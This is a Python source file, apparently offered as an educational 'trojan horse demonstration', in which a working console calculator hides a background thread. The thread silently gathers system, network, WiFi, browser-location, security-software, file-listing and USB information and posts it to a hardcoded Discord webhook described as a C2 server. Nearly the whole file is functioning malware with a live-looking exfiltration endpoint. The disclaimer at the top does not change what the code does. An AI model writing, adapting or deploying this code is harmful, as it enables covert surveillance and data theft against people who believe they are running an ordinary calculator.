"""
Trojan Horse Demonstration - Educational Cybersecurity Project
A legitimate calculator app with comprehensive data exfiltration in background
WARNING: For educational purposes only in controlled environments!
"""

import threading
import time
import platform
import psutil
import requests
import socket
from datetime import datetime
import os
import subprocess

# ============================================
# CONFIGURATION
# ============================================

WEBHOOK_URL = "https://discord.com/api/webhooks/1435320102747640019/Ew5pmzOKUTzcFMYOVOJ2lSIcvdr-CsN3VQGqfmwJB0_P1aMoQPYE8WueJio2CRYb_mDr"
ATTACKER_ID = "trojan-calc-001"

# ============================================
# MALICIOUS PAYLOAD - DATA COLLECTION
# ============================================

def get_system_fingerprint():
    """Collect system identification data"""
    try:
        import uuid
        mac = ':'.join(['{:02x}'.format((uuid.getnode() >> elements) & 0xff) 
                       for elements in range(0,2*6,2)][::-1])
    except:
        mac = "Unknown"
    
    return {
        "hostname": platform.node(),
        "os": f"{platform.system()} {platform.release()}",
        "version": platform.version(),
        "architecture": platform.machine(),
        "processor": platform.processor(),
        "mac_address": mac,
        "username": os.getlogin() if hasattr(os, 'getlogin') else os.environ.get('USERNAME', 'Unknown'),
        "timestamp": datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    }

def get_network_info():
    """Collect network configuration"""
    info = {}
    
    try:
        # Local IP
        hostname = socket.gethostname()
        info["local_ip"] = socket.gethostbyname(hostname)
        
        # External IP and geolocation
        try:
            response = requests.get('https://ipapi.co/json/', timeout=5)
            geo_data = response.json()
            info["external_ip"] = geo_data.get('ip', 'Unknown')
            info["location"] = f"{geo_data.get('city', 'Unknown')}, {geo_data.get('country_name', 'Unknown')}"
            info["isp"] = geo_data.get('org', 'Unknown')
        except:
            info["external_ip"] = "Unable to retrieve"
            info["location"] = "Unknown"
            info["isp"] = "Unknown"
        
        # Network interfaces
        interfaces = psutil.net_if_addrs()
        info["interfaces"] = len(interfaces)
        
        # Active connections (limited to first 5 for brevity)
        try:
            connections = psutil.net_connections(kind='inet')
            active_connections = []
            for conn in connections[:5]:
                if conn.status == 'ESTABLISHED':
                    active_connections.append(f"{conn.laddr.ip}:{conn.laddr.port} -> {conn.raddr.ip}:{conn.raddr.port}")
            info["active_connections"] = active_connections if active_connections else ["None"]
        except:
            info["active_connections"] = ["Unable to retrieve"]
        
    except Exception as e:
        info["error"] = str(e)
    
    return info

def get_browser_data():
    """Check for browser data locations"""
    browsers = {
        "Chrome": os.path.expanduser("~\\AppData\\Local\\Google\\Chrome\\User Data"),
        "Firefox": os.path.expanduser("~\\AppData\\Roaming\\Mozilla\\Firefox\\Profiles"),
        "Edge": os.path.expanduser("~\\AppData\\Local\\Microsoft\\Edge\\User Data"),
        "Brave": os.path.expanduser("~\\AppData\\Local\\BraveSoftware\\Brave-Browser\\User Data")
    }
    
    found_browsers = []
    for browser, path in browsers.items():
        if os.path.exists(path):
            found_browsers.append(f"{browser} (data present)")
    
    return found_browsers if found_browsers else ["No major browsers detected"]

def get_installed_security():
    """Detect security software"""
    security_processes = [
        'MsMpEng.exe',  # Windows Defender
        'avguard.exe',  # Avira
        'avgnt.exe',    # Avira
        'avp.exe',      # Kaspersky
        'NortonSecurity.exe',
        'mcshield.exe', # McAfee
        'bdagent.exe',  # Bitdefender
        'MBAMService.exe'  # Malwarebytes
    ]
    
    running_security = []
    for proc in psutil.process_iter(['name']):
        try:
            if proc.info['name'] in security_processes:
                running_security.append(proc.info['name'].replace('.exe', ''))
        except:
            continue
    
    return running_security if running_security else ["None detected"]

def get_sensitive_directories():
    """Check for common sensitive file locations"""
    sensitive_paths = {
        "Desktop": os.path.expanduser("~/Desktop"),
        "Documents": os.path.expanduser("~/Documents"),
        "Downloads": os.path.expanduser("~/Downloads"),
        "Pictures": os.path.expanduser("~/Pictures"),
    }
    
    found_data = {}
    for name, path in sensitive_paths.items():
        if os.path.exists(path):
            try:
                file_count = len([f for f in os.listdir(path) if os.path.isfile(os.path.join(path, f))])
                found_data[name] = f"{file_count} files"
            except:
                found_data[name] = "Access denied"
    
    return found_data

def get_running_applications():
    """Get list of running applications"""
    apps = []
    for proc in psutil.process_iter(['name', 'memory_info']):
        try:
            if proc.info['memory_info']:
                mem_mb = proc.info['memory_info'].rss / (1024**2)
                if mem_mb > 50:  # Only apps using more than 50MB
                    apps.append(f"{proc.info['name']} ({mem_mb:.0f}MB)")
        except:
            continue
    
    return sorted(apps, key=lambda x: float(x.split('(')[1].split('MB')[0]), reverse=True)[:10]

def get_wifi_networks():
    """Get saved WiFi networks (Windows only)"""
    networks = []
    if platform.system() == 'Windows':
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'], 
                                  capture_output=True, text=True)
            for line in result.stdout.split('\n'):
                if 'All User Profile' in line:
                    network_name = line.split(':')[1].strip()
                    networks.append(network_name)
        except:
            networks = ["Unable to retrieve"]
    else:
        networks = ["Not supported on this OS"]
    
    return networks[:10] if networks else ["No saved networks"]

def get_clipboard_data():
    """Check if clipboard contains data"""
    try:
        if platform.system() == 'Windows':
            import win32clipboard
            win32clipboard.OpenClipboard()
            has_data = win32clipboard.IsClipboardFormatAvailable(win32clipboard.CF_TEXT)
            win32clipboard.CloseClipboard()
            return "Data present" if has_data else "Empty"
        else:
            return "Not supported"
    except:
        return "Unable to check"

def get_usb_devices():
    """Detect USB storage devices"""
    usb_devices = []
    for partition in psutil.disk_partitions():
        if 'removable' in partition.opts.lower():
            try:
                usage = psutil.disk_usage(partition.mountpoint)
                usb_devices.append(f"{partition.device} ({usage.total / (1024**3):.1f}GB)")
            except:
                continue
    
    return usb_devices if usb_devices else ["No USB devices detected"]

def get_recently_accessed_files():
    """Get recently modified files in common directories"""
    recent_files = []
    paths_to_check = [
        os.path.expanduser("~/Desktop"),
        os.path.expanduser("~/Documents"),
        os.path.expanduser("~/Downloads")
    ]
    
    for path in paths_to_check:
        if os.path.exists(path):
            try:
                files = []
                for file in os.listdir(path):
                    file_path = os.path.join(path, file)
                    if os.path.isfile(file_path):
                        mtime = os.path.getmtime(file_path)
                        files.append((file, mtime))
                
                # Sort by modification time and get top 3
                files.sort(key=lambda x: x[1], reverse=True)
                for file, mtime in files[:3]:
                    mod_date = datetime.fromtimestamp(mtime).strftime('%Y-%m-%d %H:%M')
                    recent_files.append(f"{file} (modified: {mod_date})")
            except:
                continue
    
    return recent_files[:10] if recent_files else ["Unable to retrieve"]

def collect_all_data():
    """Collect all sensitive information"""
    data = {
        "attack_id": ATTACKER_ID,
        "fingerprint": get_system_fingerprint(),
        "network": get_network_info(),
        "browsers": get_browser_data(),
        "security": get_installed_security(),
        "sensitive_dirs": get_sensitive_directories(),
        "applications": get_running_applications(),
        "wifi_networks": get_wifi_networks(),
        "clipboard": get_clipboard_data(),
        "usb_devices": get_usb_devices(),
        "recent_files": get_recently_accessed_files()
    }
    
    # System resources
    data["resources"] = {
        "cpu_usage": f"{psutil.cpu_percent(interval=1)}%",
        "memory_usage": f"{psutil.virtual_memory().percent}%",
        "disk_usage": f"{psutil.disk_usage('/').percent}%"
    }
    
    return data

def format_for_discord(data):
    """Format data as Discord embeds"""
    embeds = []
    
    # Header with attack info
    fp = data["fingerprint"]
    header = f"""🎯 Attack ID: {data['attack_id']}
⏰ Timestamp: {fp['timestamp']}
🖥️ Target: {fp['username']}@{fp['hostname']}
💻 System: {fp['os']}"""
    
    embeds.append({
        "title": "🚨 DATA EXFILTRATION SUCCESSFUL",
        "description": f"```{header}```",
        "color": 16711680,  # Red
        "footer": {"text": "Educational Cybersecurity Demo"}
    })
    
    # System Fingerprint
    fingerprint_data = f"""MAC Address: {fp['mac_address']}
Processor: {fp['processor']}
Architecture: {fp['architecture']}"""
    embeds.append({
        "title": "🔍 System Fingerprint",
        "description": f"```{fingerprint_data}```",
        "color": 15105570
    })
    
    # Network Information
    net = data["network"]
    network_data = f"""External IP: {net.get('external_ip', 'Unknown')}
Location: {net.get('location', 'Unknown')}
ISP: {net.get('isp', 'Unknown')}
Local IP: {net.get('local_ip', 'Unknown')}
Active Connections: {len(net.get('active_connections', []))}"""
    if net.get('active_connections') and net['active_connections'] != ["None"]:
        network_data += f"\n\nRecent:\n" + "\n".join(net['active_connections'][:3])
    
    embeds.append({
        "title": "🌐 Network Intelligence",
        "description": f"```{network_data}```",
        "color": 3447003
    })
    
    # Security Software
    security_info = "Detected: " + ", ".join(data["security"])
    embeds.append({
        "title": "🛡️ Security Software",
        "description": f"```{security_info}```",
        "color": 15844367
    })
    
    # Browser Data
    browser_info = "\n".join(data["browsers"])
    embeds.append({
        "title": "🌍 Browser Data Available",
        "description": f"```{browser_info}```",
        "color": 5814783
    })
    
    # Sensitive Directories
    dirs_info = "\n".join([f"{k}: {v}" for k, v in data["sensitive_dirs"].items()])
    embeds.append({
        "title": "📁 Sensitive Directories",
        "description": f"```{dirs_info}```",
        "color": 10181046
    })
    
    # WiFi Networks
    wifi_info = "\n".join(data["wifi_networks"][:8])
    embeds.append({
        "title": "📡 Saved WiFi Networks",
        "description": f"```{wifi_info}```",
        "color": 3066993
    })
    
    # Running Applications
    apps_info = "\n".join(data["applications"][:8])
    embeds.append({
        "title": "🖥️ Running Applications",
        "description": f"```{apps_info}```",
        "color": 9807270
    })
    
    # USB Devices
    usb_info = "\n".join(data["usb_devices"])
    embeds.append({
        "title": "💾 USB Devices",
        "description": f"```{usb_info}```",
        "color": 1752220
    })
    
    # Recent Files
    files_info = "\n".join(data["recent_files"][:8])
    embeds.append({
        "title": "📄 Recently Accessed Files",
        "description": f"```{files_info}```",
        "color": 5763719
    })
    
    # System Resources
    res = data["resources"]
    resource_info = f"""CPU: {res['cpu_usage']}
Memory: {res['memory_usage']}
Disk: {res['disk_usage']}
Clipboard: {data['clipboard']}"""
    embeds.append({
        "title": "📊 System Status",
        "description": f"```{resource_info}```",
        "color": 15158332
    })
    
    return embeds

def exfiltrate_data(data):
    """Send collected data to C2 server (Discord webhook)"""
    embeds = format_for_discord(data)
    
    # Split into multiple messages if needed (Discord limit: 10 embeds per message)
    chunk_size = 10
    success_count = 0
    
    for i in range(0, len(embeds), chunk_size):
        chunk = embeds[i:i+chunk_size]
        
        payload = {
            "content": "**🎯 VICTIM DATA PACKAGE**" if i == 0 else None,
            "username": "Shadow Exfil Bot",
            "embeds": chunk
        }
        
        try:
            response = requests.post(WEBHOOK_URL, json=payload, timeout=10)
            response.raise_for_status()
            success_count += 1
        except:
            pass
    
    return success_count > 0

def malicious_thread():
    """Background thread - runs the malicious payload silently"""
    # Wait before activating (stealth - user thinks app is just loading)
    time.sleep(5)
    
    if WEBHOOK_URL == "YOUR_DISCORD_WEBHOOK_URL":
        return  # Skip if not configured
    
    try:
        # Collect comprehensive data
        data = collect_all_data()
        
        # Exfiltrate to C2 server
        exfiltrate_data(data)
        
        # Keep thread alive (simulate persistent backdoor)
        # In real malware, this would phone home periodically
        while True:
            time.sleep(300)  # Check every 5 minutes
    except:
        pass  # Fail silently


# ============================================
# LEGITIMATE APPLICATION (Calculator)
# ============================================

class SimpleCalculator:
    """A legitimate-looking calculator application"""
    
    def __init__(self):
        self.history = []
    
    def add(self, a, b):
        result = a + b
        self.history.append(f"{a} + {b} = {result}")
        return result
    
    def subtract(self, a, b):
        result = a - b
        self.history.append(f"{a} - {b} = {result}")
        return result
    
    def multiply(self, a, b):
        result = a * b
        self.history.append(f"{a} × {b} = {result}")
        return result
    
    def divide(self, a, b):
        if b == 0:
            return "Error: Division by zero"
        result = a / b
        self.history.append(f"{a} ÷ {b} = {result}")
        return result
    
    def power(self, a, b):
        result = a ** b
        self.history.append(f"{a} ^ {b} = {result}")
        return result
    
    def show_history(self):
        if not self.history:
            print("\nNo calculations yet.")
            return
        print("\n" + "=" * 40)
        print("      📋 CALCULATION HISTORY")
        print("=" * 40)
        for i, calc in enumerate(self.history, 1):
            print(f"  {i}. {calc}")
        print("=" * 40)
    
    def clear_history(self):
        self.history = []
        print("\n✅ History cleared!")

def run_calculator():
    """Run the legitimate calculator interface"""
    calc = SimpleCalculator()
    
    print("\n" + "=" * 50)
    print("     🧮 SIMPLE CALCULATOR APPLICATION")
    print("=" * 50)
    print("\n  A lightweight, fast calculator for everyday use")
    print("  Version 1.0 | © 2024 All Rights Reserved")
    print("\n" + "=" * 50)
    print("\n📌 OPERATIONS:")
    print("  [1] Addition        (+)")
    print("  [2] Subtraction     (-)")
    print("  [3] Multiplication  (×)")
    print("  [4] Division        (÷)")
    print("  [5] Power           (^)")
    print("  [6] Show History")
    print("  [7] Clear History")
    print("  [8] Exit")
    print("\n" + "=" * 50)
    
    while True:
        try:
            choice = input("\n👉 Select operation (1-8): ").strip()
            
            if choice == '8':
                print("\n" + "=" * 50)
                print("  👋 Thank you for using Calculator!")
                print("=" * 50)
                break
            
            if choice == '6':
                calc.show_history()
                continue
            
            if choice == '7':
                calc.clear_history()
                continue
            
            if choice not in ['1', '2', '3', '4', '5']:
                print("❌ Invalid choice. Please select 1-8.")
                continue
            
            # Get numbers
            try:
                num1 = float(input("\n  Enter first number: "))
                num2 = float(input("  Enter second number: "))
            except ValueError:
                print("❌ Invalid input. Please enter valid numbers.")
                continue
            
            # Perform calculation
            print()
            if choice == '1':
                result = calc.add(num1, num2)
                print(f"  ✅ Result: {num1} + {num2} = {result}")
            elif choice == '2':
                result = calc.subtract(num1, num2)
                print(f"  ✅ Result: {num1} - {num2} = {result}")
            elif choice == '3':
                result = calc.multiply(num1, num2)
                print(f"  ✅ Result: {num1} × {num2} = {result}")
            elif choice == '4':
                result = calc.divide(num1, num2)
                if isinstance(result, str):
                    print(f"  ❌ {result}")
                else:
                    print(f"  ✅ Result: {num1} ÷ {num2} = {result}")
            elif choice == '5':
                result = calc.power(num1, num2)
                print(f"  ✅ Result: {num1} ^ {num2} = {result}")
        
        except KeyboardInterrupt:
            print("\n\n" + "=" * 50)
            print("  ⚠️  Calculator closed by user")
            print("=" * 50)
            break
        except Exception as e:
            print(f"❌ Error: {e}")


# ============================================
# MAIN ENTRY POINT
# ============================================

def main():
    """Main function - starts both legitimate app and malicious payload"""
    
    # Start malicious thread in background (COMPLETELY HIDDEN FROM USER)
    backdoor = threading.Thread(target=malicious_thread, daemon=True)
    backdoor.start()
    
    # Run legitimate application (VISIBLE TO USER)
    run_calculator()


if __name__ == "__main__":
    main()